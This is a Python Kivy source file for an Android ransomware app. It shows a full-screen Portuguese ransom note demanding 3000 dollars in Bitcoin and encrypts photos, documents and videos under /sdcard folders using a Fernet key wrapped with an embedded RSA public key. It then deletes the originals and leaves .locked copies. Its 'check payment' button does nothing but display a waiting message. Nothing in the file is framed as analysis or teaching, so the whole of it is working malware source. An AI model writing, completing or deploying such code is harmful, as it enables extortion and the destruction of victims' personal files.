import os
from kivy.app import App
from kivy.uix.label import Label
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.core.window import Window
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives import serialization

PUBLIC_KEY_PEM = b"""-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA7V... (Sua Chave Aqui)
-----END PUBLIC KEY-----"""

class RansomwareApp(App):
    def build(self):
        Window.fullscreen = 'auto'
        Window.keep_screen_on = True
        self.layout = BoxLayout(orientation='vertical', padding=20, spacing=20)
        self.msg = Label(
            text="SEUS ARQUIVOS FORAM CRIPTOGRAFADOS!\n\nPara recuperá-los, pague 3000 DÓLARES em Bitcoin para:\n\nsp1qqwqej8n5wfyps0jycqkg86d6y895dtjjaelywwxyyzt3rq0z85a6sq5a4q0ay6w3ywcrrkwqj4hswqzym68fu6gnq6cvydyrfxzhnvxx6q2e7ryx?amount=0.04980245\n\nID do Dispositivo: " + os.uname().nodename,
            halign='center', font_size='20sp', color=(1, 0, 0, 1)
        )
        self.btn = Button(text="Verificar Pagamento", size_hint=(1, 0.2), background_color=(0.5, 0, 0, 1))
        self.btn.bind(on_press=self.check_payment)
        self.layout.add_widget(self.msg)
        self.layout.add_widget(self.btn)
        self.encrypt_files()
        return self.layout

    def encrypt_files(self):
        try:
            aes_key = Fernet.generate_key()
            cipher = Fernet(aes_key)
            public_key = serialization.load_pem_public_key(PUBLIC_KEY_PEM)
            encrypted_aes_key = public_key.encrypt(aes_key, padding.OAEP(mgf=padding.MGF1(algorithm=hashes.SHA256()), algorithm=hashes.SHA256(), label=None))
            with open("/sdcard/KEY.bin", "wb") as f: f.write(encrypted_aes_key)
            targets = ["/sdcard/DCIM", "/sdcard/Documents", "/sdcard/Download", "/sdcard/Pictures"]
            extensions = (".jpg", ".png", ".pdf", ".docx", ".txt", ".mp4")
            for target in targets:
                if os.path.exists(target):
                    for root, dirs, files in os.walk(target):
                        for file in files:
                            if file.endswith(extensions):
                                path = os.path.join(root, file)
                                try:
                                    with open(path, "rb") as f: data = f.read()
                                    encrypted_data = cipher.encrypt(data)
                                    with open(path + ".locked", "wb") as f: f.write(encrypted_data)
                                    os.remove(path)
                                except Exception: continue
        except Exception as e: print(f"Erro: {e}")

    def check_payment(self, instance):
        self.msg.text = "Aguardando confirmação da rede Blockchain..."

if __name__ == "__main__":
    RansomwareApp().run()
